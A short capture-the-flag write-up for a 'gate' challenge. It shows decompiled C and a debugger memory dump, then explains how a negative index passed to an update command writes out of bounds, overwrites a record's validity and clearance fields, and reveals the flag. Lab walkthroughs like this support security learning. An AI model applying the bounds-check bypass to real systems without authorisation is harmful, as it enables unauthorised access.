# Jersey CTF 2026 - gate
An easy challenge with oob bug, the challenge is a custom console with out of bound bug inside `cmd_update` function:
```c
int __fastcall cmd_update(int idx, int a1, int a2)
{
  if ( idx > 3 )
    return puts(s: "DENIED");
  dword_4040C8[6 * idx] = a1;
  dword_4040CC[6 * idx] = a2;
  return puts(s: "UPDATED");
}
```
Therefore, I can overwrite the 2 value of `NEPT-1070` with `idx = -1` at `0x4040b0` and `0x4040b4`.

```c
pwndbg> tel 0x4040a0 50
00:0000│     0x4040a0 (DB) ◂— 'NEPT-1070'
01:0008│     0x4040a8 (DB+8) ◂— 0x30 /* '0' */
02:0010│     0x4040b0 (DB+16) ◂— 0x500000000
03:0018│     0x4040b8 (DB+24) ◂— 'MARS-0214'
04:0020│     0x4040c0 (DB+32) ◂— 0x34 /* '4' */
05:0028│     0x4040c8 (DB+40) ◂— 0x100000001
06:0030│     0x4040d0 (DB+48) ◂— 'JUPI-0428'
07:0038│     0x4040d8 (DB+56) ◂— 0x38 /* '8' */
08:0040│     0x4040e0 (DB+64) ◂— 0x200000001
09:0048│     0x4040e8 (DB+72) ◂— 'SATU-0642'
0a:0050│     0x4040f0 (DB+80) ◂— 0x32 /* '2' */
0b:0058│     0x4040f8 (DB+88) ◂— 0x300000001
0c:0060│     0x404100 (DB+96) ◂— 'URAN-0856'
0d:0068│     0x404108 (DB+104) ◂— 0x36 /* '6' */
0e:0070│     0x404110 (DB+112) ◂— 0x400000001
```
Check the block of code inside `cmd_status`, there are specific constraints for `NEPT-1070` before it output the flag
```c
int __fastcall cmd_status(const char *name)
{
  int result; // eax
  int i; // [rsp+1Ch] [rbp-4h]
...
  if ( strncmp(s1: DB, s2: name, n: 0xFu) != 0 )
    return puts(s: "NOT FOUND");
  printf(format: "FOUND: %s valid=%d clearance=%d\n", DB, dword_4040B0, dword_4040B4);
  result = dword_4040B0;
  if ( dword_4040B0 == 1 )
  {
    result = dword_4040B4;
    if ( dword_4040B4 > 4 )
    {
      puts(s: "JCTF{OFFLINE_FAKE_FLAG}");
      return print_transit_notice();
    }
  }
  return result;
}
```
Fortunately, I can control `dword_4040B0` and `dword_4040B4` with the `out of bound` write in `cmd_update`. So I just need to input:
```c
update -1 1 5

// Then

status NEPT-1070
```
And we're getting the flag
![alt text](./assets/image.png)
